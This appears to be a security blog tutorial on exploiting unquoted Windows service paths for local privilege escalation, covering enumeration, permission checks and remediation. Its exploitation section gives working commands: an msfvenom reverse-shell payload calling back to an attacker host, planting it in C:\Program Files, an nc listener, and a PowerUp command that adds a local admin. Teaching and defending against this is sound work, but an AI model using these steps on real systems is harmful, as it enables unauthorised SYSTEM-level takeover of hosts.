---
title: "Unquoted Service Path - Windows Local Privilege Escalation"
date: 2026-11-10 20:00:00
categories:
  - [Active Directory, Windows, Post-Exploitation, Windows Privesc, Services]
tags: [Privilege Escalation, Windows, Services, PowerUp, Post-Exploitation]
index_img: /img/enumeration_windows.png
banner_img: /img/bg.jpg
description: "Unquoted service paths let a low-privileged user plant a binary Windows runs as SYSTEM. How the path-parsing bug works, how to find it, confirm it, exploit it, and fix it."
---


## What Is It?

A Windows **service** is a background program that starts automatically and runs
under a specific account — very often **SYSTEM**, the most powerful account on the
machine. Each service has a setting called the **ImagePath** (also shown as
`binPath`): the location on disk of the executable the service runs.

<!-- more -->

When that path contains **spaces** and is **not wrapped in quotes**, Windows
becomes ambiguous about where the program name actually ends. Consider a service
configured like this:

```
C:\Program Files\Vuln App\service.exe
```

Because there are no quotes, Windows cannot tell whether the executable is
`C:\Program.exe`, `C:\Program Files\Vuln.exe`, or the real
`C:\Program Files\Vuln App\service.exe`. So at startup it tries each candidate
**left to right**, appending `.exe` and stopping at the first file it finds:

```
1.  C:\Program.exe
2.  C:\Program Files\Vuln.exe
3.  C:\Program Files\Vuln App\service.exe   <-- the legitimate binary
```

Normally the real binary at the end wins. But if an attacker can **write a
malicious executable into one of the earlier locations**, Windows runs *that*
file instead — and it runs it **as the service's account (usually SYSTEM)**.

That is the whole vulnerability: a path-parsing ambiguity that lets a low-
privileged user plant a binary Windows will execute with high privileges.

### Requirements for exploitation

Two conditions must both be true:

1. **An unquoted service path that contains a space** — the misconfiguration
   itself.
2. **Write access to one of the intermediate directories** (e.g. `C:\` or
   `C:\Program Files\`) so you can drop your payload where Windows looks first.

The first is common; the second is rarer on hardened systems. Finding an
unquoted path is only a *candidate* — you must confirm the write access before
it becomes a real privilege-escalation path.

---

## Enumeration

### Using PowerUp

The quickest way to find unquoted service paths is PowerUp's `Get-ServiceUnquoted`,
which returns every service whose `ImagePath` is unquoted **and** contains a
space:

```powershell
Get-ServiceUnquoted -Verbose
```

Example output:

```
ServiceName   : VulnSvc
Path          : C:\Program Files\Vuln App\service.exe
ModifiablePath: @{ModifiablePath=C:\; ...}
StartName     : LocalSystem
```

`StartName : LocalSystem` confirms the service runs as SYSTEM — exactly what we
want.

### Using native Windows commands (no tooling)

If you cannot drop PowerUp on the box, WMI and `sc` do the same job:

```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
```

This lists auto-start services, excludes anything in `C:\Windows\`, and filters
out paths that are already quoted — leaving the vulnerable candidates.

PowerShell equivalent:

```powershell
Get-CimInstance -ClassName Win32_Service |
    Where-Object { $_.PathName -notmatch '^\s*"' -and $_.PathName -match '\s' -and $_.PathName -notmatch 'C:\\Windows\\' } |
    Select-Object Name, StartName, PathName
```

---

## Checking Directory Permissions

Finding an unquoted path is not enough — you need to **write a file** into one of
the directories Windows checks before it reaches the real binary. For the path
`C:\Program Files\Vuln App\service.exe`, the candidate drop locations are:

```
C:\                 -> C:\Program.exe
C:\Program Files\   -> C:\Program Files\Vuln.exe
```

Check whether your current user can write to those folders with `icacls`:

```cmd
icacls "C:\Program Files"
```

Look in the output for your user, your groups, or broad principals that grant
write-type access:

```
BUILTIN\Users:(W)                  <-- plain write
BUILTIN\Users:(M)                  <-- modify
BUILTIN\Users:(F)                  <-- full control
NT AUTHORITY\Authenticated Users:(M)
Everyone:(W)
```

Any of `(W)`, `(M)`, `(F)`, `(WD)` (write data / add file) for a group you belong
to means you can drop a file there.

PowerUp also flags this automatically — its output includes a `ModifiablePath`
field showing exactly which intermediate directory your account can write to, so
you often don't have to check manually:

```powershell
Get-ServiceUnquoted | Select-Object ServiceName, Path, ModifiablePath
```

If no intermediate directory is writable, this service is a dead end — move on
to the next candidate.

---

## Exploiting the Unquoted Service Path

Once you have (1) an unquoted path with a space and (2) write access to an
intermediate directory, the exploit is to place a malicious executable at the
name Windows will try **before** the real binary.

For `C:\Program Files\Vuln App\service.exe`, the first writable candidate is
usually `C:\Program Files\Vuln.exe`.

### Step 1 — Build the payload

Generate a service-compatible executable. A common choice is an MSFVenom reverse
shell:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker-ip> LPORT=4444 -f exe -o Vuln.exe
```

> A standard payload works for a quick SYSTEM shell, but note that a raw reverse
> shell may not respond to Service Control Manager correctly and can time out.
> For a stable result, use a payload built to behave as a service (e.g.
> `msfvenom ... -f exe-service`), or have the payload spawn your real logic in a
> child process and return immediately.

### Step 2 — Drop it in the writable directory

Place the payload at the exact name Windows resolves first:

```cmd
copy Vuln.exe "C:\Program Files\Vuln.exe"
```

Now the directory contains:

```
C:\Program Files\Vuln.exe        <-- YOUR payload (tried first)
C:\Program Files\Vuln App\service.exe   <-- real binary (never reached)
```

### Step 3 — Trigger the service

Start a listener on your attacking machine first:

```bash
nc -lvnp 4444
```

Then restart the service so Windows re-resolves the path:

```cmd
sc stop VulnSvc
sc start VulnSvc
```

If you lack permission to restart the service, a **machine reboot** achieves the
same thing (auto-start services run on boot). When the service starts, Windows
walks the path, finds `C:\Program Files\Vuln.exe` first, and executes it — **as
SYSTEM**. Your listener catches a SYSTEM shell.

### Step 4 — Confirm and clean up

```cmd
whoami
nt authority\system
```

You have gone from a low-privileged user to **SYSTEM** (local administrator).
When finished, remove your planted binary to leave the host clean:

```cmd
del "C:\Program Files\Vuln.exe"
```

### Automating with PowerUp

PowerUp can handle the whole write-and-abuse flow for you where a modifiable
path exists:

```powershell
# Builds a service binary that adds a local admin, drops it, and triggers it
Write-ServiceBinary -Name 'VulnSvc' -Path "C:\Program Files\Vuln.exe"
```

---

## Remediation

For defenders, the fix is simple and should be applied everywhere:

- **Quote every service path.** Wrap the full `ImagePath` in double quotes:
  `"C:\Program Files\Vuln App\service.exe"`. Windows then treats it as one
  token and the ambiguity disappears.
- **Lock down directory permissions.** Standard users should never have write
  access to `C:\`, `C:\Program Files\`, or `C:\Program Files (x86)\`.
- **Audit regularly.** Run the enumeration queries above as a periodic check so
  newly installed software with sloppy installers gets caught.

Fixing either condition — the quotes **or** the writable directory — breaks the
attack. Fixing both is best practice.

---

## Summary

| Step | Action | Tool |
|------|--------|------|
| Enumerate | Find unquoted paths with spaces | `Get-ServiceUnquoted` / `wmic` |
| Check perms | Confirm write access to an intermediate dir | `icacls` / `ModifiablePath` |
| Exploit | Drop payload at the first-resolved name | `msfvenom` + `copy` |
| Trigger | Restart the service or reboot | `sc stop/start` |
| Result | Code execution as SYSTEM | `whoami` → `nt authority\system` |

The unquoted service path is a classic, still-common Windows privilege-
escalation primitive. It costs nothing to find, it's trivial to exploit when the
directory permissions line up, and it's just as trivial to fix — which is exactly
why it remains worth checking on every engagement.
